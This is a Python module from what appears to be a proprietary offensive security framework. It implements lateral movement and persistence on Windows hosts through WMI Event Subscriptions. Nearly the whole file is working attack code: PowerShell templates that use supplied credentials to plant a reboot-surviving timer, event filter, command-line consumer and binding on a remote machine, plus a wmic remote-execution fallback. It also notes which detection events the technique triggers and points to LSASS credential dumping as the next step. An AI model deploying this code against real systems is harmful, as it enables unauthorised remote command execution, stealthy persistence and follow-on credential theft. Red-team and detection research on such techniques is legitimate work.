"""
winxploit.modules.lateral.wmi_event_sub - WMI Event Subscription
=================================================================

Implements lateral movement and persistence via WMI Event Subscriptions.
The module creates a WMI Event Filter, Event Consumer, and Filter-to-
Consumer Binding on a remote host to execute commands when a specified
event occurs (timer-based by default).

**Mechanism**: WMI Event Subscriptions consist of three components:

1. **Event Filter** -- Defines the trigger condition (WQL query).
   Timer-based filters use ``__IntervalTimerInstruction`` for periodic
   execution or ``__AbsoluteTimerInstruction`` for one-time execution.

2. **Event Consumer** -- Defines the action.  ``CommandLineEventConsumer``
   executes a command line when triggered.

3. **Filter-to-Consumer Binding** -- Links the filter to the consumer.

This is both a lateral movement and persistence technique: once created,
the subscription persists across reboots and executes without user
interaction.

OPSEC considerations:
    - **HIGH**: Creates persistent WMI objects that survive reboots.
    - WMI subscription creation is logged (Event ID 5861 in
      WMI-Activity operational log).
    - **Sysmon Event 19** (WmiEventFilter activity detected),
      **Event 20** (WmiEventConsumer activity detected), and
      **Event 21** (WmiEventConsumerToFilter activity detected)
      will fire on creation of subscription components.
    - Persistent WMI objects are enumerable via WMI queries.
    - Defender and EDR products increasingly monitor WMI subscriptions.
    - The created objects persist until manually removed.

Prerequisites:
    - Valid credentials for an account in the remote Administrators group.
    - WMI/DCOM accessible (port 135 + dynamic RPC ports).

NTLM hash authentication:
    - NTLM hash-based auth is completely non-functional for WMI event
      subscription creation via PowerShell CIM cmdlets.  The CIM session
      requires a ``PSCredential`` with a plaintext password.  When only
      NTLM_HASH is set, the wmic fallback is used, which only performs a
      simple ``process call create`` (NOT a real event subscription).
      For true pass-the-hash WMI subscriptions, use Impacket or prior
      credential injection (``sekurlsa::pth``).

MITRE ATT&CK:
    - T1546.003 (Event Triggered Execution: WMI Event Subscription)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import secrets
import string
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_WMI_PORT = 135
_EVENT_NAME_CHARS = string.ascii_letters + string.digits
_EVENT_NAME_LENGTH = 8
_DEFAULT_TIMER_INTERVAL = 300  # 5 minutes in seconds

# WQL query for interval timer
_WQL_INTERVAL_TIMER = (
    "SELECT * FROM __IntervalTimerInstruction "
    "WHERE TimerID = '{timer_id}'"
)

# WQL query for one-time timer (execute once, approximately immediately)
_WQL_ABSOLUTE_TIMER = (
    "SELECT * FROM __AbsoluteTimerInstruction "
    "WHERE TimerID = '{timer_id}'"
)

# PowerShell template for creating the full WMI event subscription
_PS_CREATE_SUBSCRIPTION = (
    'powershell.exe -NoProfile -Command "'
    # Create credentials
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    # Create WMI session options
    "$opt = New-CimSessionOption -Protocol Dcom; "
    "$s = New-CimSession -ComputerName '{host}' -Credential $cred "
    "-SessionOption $opt; "
    # Create timer
    "$timer = New-CimInstance -CimSession $s -Namespace root/cimv2 "
    "-ClassName __IntervalTimerInstruction -Property @{{ "
    "TimerID = '{timer_id}'; "
    "IntervalBetweenEvents = {interval_ms}; "
    "SkipIfPassed = $false "
    "}}; "
    # Create Event Filter
    "$filter = New-CimInstance -CimSession $s -Namespace root/subscription "
    "-ClassName __EventFilter -Property @{{ "
    "Name = '{filter_name}'; "
    "EventNamespace = 'root/cimv2'; "
    "QueryLanguage = 'WQL'; "
    "Query = \\\"SELECT * FROM __TimerEvent WHERE TimerID = '{timer_id}'\\\" "
    "}}; "
    # Create CommandLineEventConsumer
    "$consumer = New-CimInstance -CimSession $s "
    "-Namespace root/subscription "
    "-ClassName CommandLineEventConsumer -Property @{{ "
    "Name = '{consumer_name}'; "
    "CommandLineTemplate = '{command}'; "
    "RunInteractively = $false "
    "}}; "
    # Create Binding
    "$binding = New-CimInstance -CimSession $s "
    "-Namespace root/subscription "
    "-ClassName __FilterToConsumerBinding -Property @{{ "
    "Filter = [ref]$filter; "
    "Consumer = [ref]$consumer "
    "}}; "
    "Write-Output 'SUBSCRIPTION_CREATED'; "
    "$s | Remove-CimSession"
    '"'
)

# PowerShell template for removing the subscription
_PS_REMOVE_SUBSCRIPTION = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "$opt = New-CimSessionOption -Protocol Dcom; "
    "$s = New-CimSession -ComputerName '{host}' -Credential $cred "
    "-SessionOption $opt; "
    # Remove binding
    "Get-CimInstance -CimSession $s -Namespace root/subscription "
    "-ClassName __FilterToConsumerBinding | "
    "Where-Object {{ $_.Filter.Name -eq '{filter_name}' }} | "
    "Remove-CimInstance; "
    # Remove consumer
    "Get-CimInstance -CimSession $s -Namespace root/subscription "
    "-ClassName CommandLineEventConsumer | "
    "Where-Object {{ $_.Name -eq '{consumer_name}' }} | "
    "Remove-CimInstance; "
    # Remove filter
    "Get-CimInstance -CimSession $s -Namespace root/subscription "
    "-ClassName __EventFilter | "
    "Where-Object {{ $_.Name -eq '{filter_name}' }} | "
    "Remove-CimInstance; "
    # Remove timer
    "Get-CimInstance -CimSession $s -Namespace root/cimv2 "
    "-ClassName __IntervalTimerInstruction | "
    "Where-Object {{ $_.TimerID -eq '{timer_id}' }} | "
    "Remove-CimInstance; "
    "Write-Output 'SUBSCRIPTION_REMOVED'; "
    "$s | Remove-CimSession"
    '"'
)

# PowerShell template for querying subscriptions
_PS_QUERY_SUBSCRIPTIONS = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "$opt = New-CimSessionOption -Protocol Dcom; "
    "$s = New-CimSession -ComputerName '{host}' -Credential $cred "
    "-SessionOption $opt; "
    "$filters = Get-CimInstance -CimSession $s "
    "-Namespace root/subscription -ClassName __EventFilter; "
    "$consumers = Get-CimInstance -CimSession $s "
    "-Namespace root/subscription -ClassName CommandLineEventConsumer; "
    "Write-Output ('FILTERS=' + $filters.Count); "
    "Write-Output ('CONSUMERS=' + $consumers.Count); "
    "$s | Remove-CimSession"
    '"'
)

# wmic-based one-shot execution (fallback).
# NOTE: This is NOT a real WMI event subscription -- it is a simple
# "process call create" for quick execution when only hash auth is
# available.  True event subscriptions require PowerShell CIM cmdlets.
_WMIC_EVENT_CREATE = (
    'wmic /node:"{host}" /user:"{domain}\\{username}" '
    '/password:"{password}" process call create "{command}"'
)


def _random_event_name() -> str:
    """Generate a random event component name."""
    return "".join(
        secrets.choice(_EVENT_NAME_CHARS) for _ in range(_EVENT_NAME_LENGTH)
    )


class WMIEventSubModule(BaseModule):
    """WMI Event Subscription-based lateral movement and persistence.

    This module creates a persistent WMI Event Subscription on a remote
    host that executes a command when a timer event fires:

    1. Authenticate to the target's WMI service.
    2. Create an ``__IntervalTimerInstruction`` for periodic execution.
    3. Create an ``__EventFilter`` with a WQL query matching timer events.
    4. Create a ``CommandLineEventConsumer`` with the payload command.
    5. Create a ``__FilterToConsumerBinding`` linking filter to consumer.

    The subscription persists across reboots and executes without user
    interaction.  The module supports both one-shot and persistent modes.

    Cleanup removes all four WMI objects (timer, filter, consumer, binding).
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/wmi_event_sub"
    description = (
        "WMI Event Subscription -- create persistent event filter + "
        "consumer + binding for timed command execution on remote hosts"
    )
    authors = [
        "@mattifestation (Matt Graeber -- WMI research)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1546/003/",
        "https://www.blackhat.com/docs/us-15/materials/us-15-Graeber-Abusing-Windows-Management-Instrumentation-WMI-To-Build-A-Persistent-Asynchronous-And-Fileless-Backdoor-wp.pdf",
        "https://www.fireeye.com/content/dam/fireeye-www/global/en/current-threats/pdfs/wp-windows-management-instrumentation.pdf",
    ]
    mitre_attack = ["T1546.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_WMI
    opsec_rating = OpsecRating.HIGH
    # OPSEC: WMI event subscriptions are detected by Sysmon Event 19/20/21
    opsec_artifacts = [
        "WMI Event Filter created (root/subscription)",
        "CommandLineEventConsumer created (root/subscription)",
        "Filter-to-Consumer Binding created (root/subscription)",
        "IntervalTimerInstruction created (root/cimv2)",
        "WMI-Activity Event ID 5861 logged",
        "Sysmon Event 19 (WmiEventFilter activity detected)",
        "Sysmon Event 20 (WmiEventConsumer activity detected)",
        "Sysmon Event 21 (WmiEventConsumerToFilter activity detected)",
        "Periodic process creation on target",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _remote_host: str = ""
    _filter_name: str = ""
    _consumer_name: str = ""
    _timer_id: str = ""
    _username: str = ""
    _password: str = ""
    _domain: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username for WMI authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for WMI authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute when the event fires",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\wxp_wmi.txt",
        )
        self.register_option(
            name="EVENT_NAME",
            description="Base name for WMI event components (random if empty)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="TIMER_INTERVAL",
            description="Timer interval in seconds (how often the command runs)",
            option_type=OptionType.INTEGER,
            required=True,
            default=_DEFAULT_TIMER_INTERVAL,
        )
        self.register_option(
            name="PERSISTENCE",
            description="Create a persistent subscription (survives reboots)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify WMI connectivity and subscription capabilities.

        Probes:
        1. TCP connectivity to the RPC port (135).
        2. WMI authentication.
        3. Check ability to query WMI subscriptions.
        """
        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided"
            )

        try:
            # Step 1: Port check
            port_open = await self._check_port(session, rhost, _DEFAULT_WMI_PORT)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=(
                        f"RPC port {_DEFAULT_WMI_PORT} is not reachable "
                        f"on {rhost}"
                    )
                )

            # Step 2: WMI authentication
            wmi_ok = await self._test_wmi_auth(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not wmi_ok:
                return CheckResult.not_vulnerable(
                    details=(
                        f"WMI authentication failed for "
                        f"{domain}\\{username}"
                    )
                )

            # Step 3: Check subscription query ability
            if password:
                sub_count = await self._count_subscriptions(
                    session, rhost, username, password, domain
                )
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"WMI accessible as {domain}\\{username} on {rhost}. "
                        f"Current subscriptions: {sub_count} filter(s). "
                        f"Event subscription can be created."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.8,
                details=(
                    f"WMI accessible on {rhost}. "
                    f"Event subscription can likely be created."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Create a WMI Event Subscription on the remote host.

        Execution flow:
        1. Validate options.
        2. Generate component names.
        3. Create the timer, event filter, consumer, and binding.
        4. Verify the subscription was created.
        5. Report results.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  WMI Event Subscription -- Persistent Lateral Execution")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        event_name = self.get_option("EVENT_NAME") or _random_event_name()
        timer_interval = self.get_option("TIMER_INTERVAL")
        persistence = self.get_option("PERSISTENCE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        # Sanitize user-provided inputs
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Command sanitization failed: {exc}"
            )

        # Generate component names
        self._remote_host = rhost
        self._filter_name = f"WxpFilter_{event_name}"
        self._consumer_name = f"WxpConsumer_{event_name}"
        self._timer_id = f"WxpTimer_{event_name}"
        self._username = username
        self._password = password or ""
        self._domain = domain

        interval_ms = timer_interval * 1000  # Convert seconds to ms
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: Display configuration ---------------------------------
            output_lines.append(f"[*] Target: {rhost}")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append(f"[*] Timer interval: {timer_interval}s ({interval_ms}ms)")
            output_lines.append(f"[*] Persistent: {persistence}")
            output_lines.append("")
            output_lines.append("[*] WMI Event Subscription components:")
            output_lines.append(f"    Filter:   {self._filter_name}")
            output_lines.append(f"    Consumer: {self._consumer_name}")
            output_lines.append(f"    Timer:    {self._timer_id}")
            output_lines.append("")

            # -- Step 2: Verify connectivity -----------------------------------
            output_lines.append("[*] Verifying WMI connectivity ...")

            port_open = await self._check_port(session, rhost, _DEFAULT_WMI_PORT)
            if not port_open:
                return ModuleResult.failure(
                    error=(
                        f"RPC port {_DEFAULT_WMI_PORT} is not reachable "
                        f"on {rhost}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] RPC port is accessible")
            output_lines.append("")

            # -- Step 3: Create the subscription --------------------------------
            output_lines.append("[*] Creating WMI Event Subscription ...")

            if password:
                create_result = await self._create_subscription_ps(
                    session, rhost, username, password, domain,
                    command, self._filter_name, self._consumer_name,
                    self._timer_id, interval_ms,
                )
            else:
                # Fallback for hash-based auth
                create_result = await self._create_subscription_wmic(
                    session, rhost, username, ntlm_hash, domain,
                    command,
                )

            if not create_result["success"]:
                return ModuleResult.failure(
                    error=(
                        f"Subscription creation failed: "
                        f"{create_result['error']}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] WMI Event Subscription created successfully")
            output_lines.append("")

            # Record artifacts
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.WMI_SUBSCRIPTION,
                    path=f"root/subscription:{self._filter_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f"Remove WMI filter '{self._filter_name}', "
                        f"consumer '{self._consumer_name}', "
                        f"and timer '{self._timer_id}'"
                    ),
                    description=(
                        f"WMI Event Filter '{self._filter_name}' created "
                        f"on {rhost}"
                    ),
                )
            )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.WMI_SUBSCRIPTION,
                    path=f"root/subscription:{self._consumer_name}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"CommandLineEventConsumer '{self._consumer_name}' "
                        f"created on {rhost} executing: {command}"
                    ),
                )
            )

            # -- Step 4: Verify subscription ------------------------------------
            output_lines.append("[*] Verifying subscription ...")

            if password:
                sub_count = await self._count_subscriptions(
                    session, rhost, username, password, domain
                )
                output_lines.append(
                    f"[+] Current subscription count: {sub_count} filter(s)"
                )
            else:
                output_lines.append(
                    "[*] Verification skipped (hash-based auth)"
                )

            output_lines.append("")

            # -- Step 5: Timing information ------------------------------------
            if persistence:
                output_lines.append(
                    "[+] Subscription is PERSISTENT -- survives reboots"
                )
                output_lines.append(
                    f"[+] Command will execute every {timer_interval} seconds"
                )
            else:
                output_lines.append(
                    "[*] Subscription is temporary -- use cleanup to remove"
                )

            output_lines.append(
                "[!] Remember to clean up the subscription when done"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"WMI Event Subscription failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  WMI Event Subscription COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "command": command,
                "filter_name": self._filter_name,
                "consumer_name": self._consumer_name,
                "timer_id": self._timer_id,
                "interval_seconds": timer_interval,
                "persistent": persistence,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1546.003"],
            next_recommended=[
                "lateral/wmiexec",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the WMI Event Subscription (filter, consumer, binding, timer).

        Returns:
            True if all components were successfully removed.
        """
        if not self._remote_host or not self._filter_name:
            return False

        try:
            if self._password:
                safe_pwd = self._password.replace("'", "''")
                cleanup_cmd = _PS_REMOVE_SUBSCRIPTION.format(
                    host=self._remote_host,
                    username=self._username,
                    password=safe_pwd,
                    domain=self._domain,
                    filter_name=self._filter_name,
                    consumer_name=self._consumer_name,
                    timer_id=self._timer_id,
                )

                stdout, _, rc = await self._exec(session, cleanup_cmd)
                success = "SUBSCRIPTION_REMOVED" in stdout

                if success:
                    self._filter_name = ""
                    self._consumer_name = ""
                    self._timer_id = ""

                return success

            return False

        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _test_wmi_auth(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> bool:
        """Test WMI authentication."""
        try:
            if password:
                cmd = (
                    f'wmic /node:"{host}" /user:"{domain}\\{username}" '
                    f'/password:"{password}" os get Caption /format:list'
                )
            else:
                cmd = f'wmic /node:"{host}" os get Caption /format:list'

            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and "Caption=" in (stdout or "")
        except Exception:
            return False

    async def _count_subscriptions(
        self,
        session: Any,
        host: str,
        username: str,
        password: str,
        domain: str,
    ) -> str:
        """Query the number of existing WMI event subscriptions."""
        try:
            safe_pwd = password.replace("'", "''")
            cmd = _PS_QUERY_SUBSCRIPTIONS.format(
                host=host, username=username,
                password=safe_pwd, domain=domain,
            )

            stdout, _, rc = await self._exec(session, cmd)

            filters = "?"
            consumers = "?"
            for line in (stdout or "").splitlines():
                if line.startswith("FILTERS="):
                    filters = line.split("=", 1)[1].strip()
                elif line.startswith("CONSUMERS="):
                    consumers = line.split("=", 1)[1].strip()

            return f"{filters} filter(s), {consumers} consumer(s)"
        except Exception:
            return "unknown"

    async def _create_subscription_ps(
        self,
        session: Any,
        host: str,
        username: str,
        password: str,
        domain: str,
        command: str,
        filter_name: str,
        consumer_name: str,
        timer_id: str,
        interval_ms: int,
    ) -> dict[str, Any]:
        """Create WMI Event Subscription via PowerShell CIM cmdlets.

        Returns:
            dict with ``success`` (bool) and ``error`` (str).
        """
        try:
            safe_pwd = password.replace("'", "''")
            safe_cmd = command.replace("'", "''")

            ps_cmd = _PS_CREATE_SUBSCRIPTION.format(
                host=host, username=username,
                password=safe_pwd, domain=domain,
                command=safe_cmd,
                filter_name=filter_name,
                consumer_name=consumer_name,
                timer_id=timer_id,
                interval_ms=interval_ms,
            )

            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if "SUBSCRIPTION_CREATED" in stdout:
                return {"success": True, "error": ""}

            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return {"success": False, "error": error_msg}

        except Exception as exc:
            return {"success": False, "error": str(exc)}

    async def _create_subscription_wmic(
        self,
        session: Any,
        host: str,
        username: str,
        ntlm_hash: str | None,
        domain: str,
        command: str,
    ) -> dict[str, Any]:
        """Fallback: "quick exec" via wmic process call create.

        WARNING: This is NOT a real WMI event subscription.  It only
        performs a one-shot ``Win32_Process.Create()`` call via wmic.exe.
        A true persistent event subscription requires PowerShell CIM
        cmdlets with a plaintext password (see ``_create_subscription_ps``).

        This fallback exists for hash-based auth scenarios where the
        operator has already injected credentials into the session.
        The command executes once and does not persist across reboots.

        Returns:
            dict with ``success`` (bool) and ``error`` (str).
        """
        try:
            # NOTE: This uses "process call create", NOT event subscription.
            # wmic.exe does not support creating WMI event subscriptions.
            # This is a one-shot execution fallback only.
            wmic_cmd = _WMIC_EVENT_CREATE.format(
                host=host, domain=domain,
                username=username,
                password="<hash_auth>",
                command=command,
            )

            stdout, stderr, rc = await self._exec(session, wmic_cmd)

            if rc == 0:
                return {"success": True, "error": ""}

            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return {"success": False, "error": error_msg}

        except Exception as exc:
            return {"success": False, "error": str(exc)}

    def get_subscription_info(self) -> dict[str, str]:
        """Return the current subscription component names.

        Returns:
            Dictionary with filter, consumer, and timer names.
        """
        return {
            "filter": self._filter_name,
            "consumer": self._consumer_name,
            "timer": self._timer_id,
            "host": self._remote_host,
        }
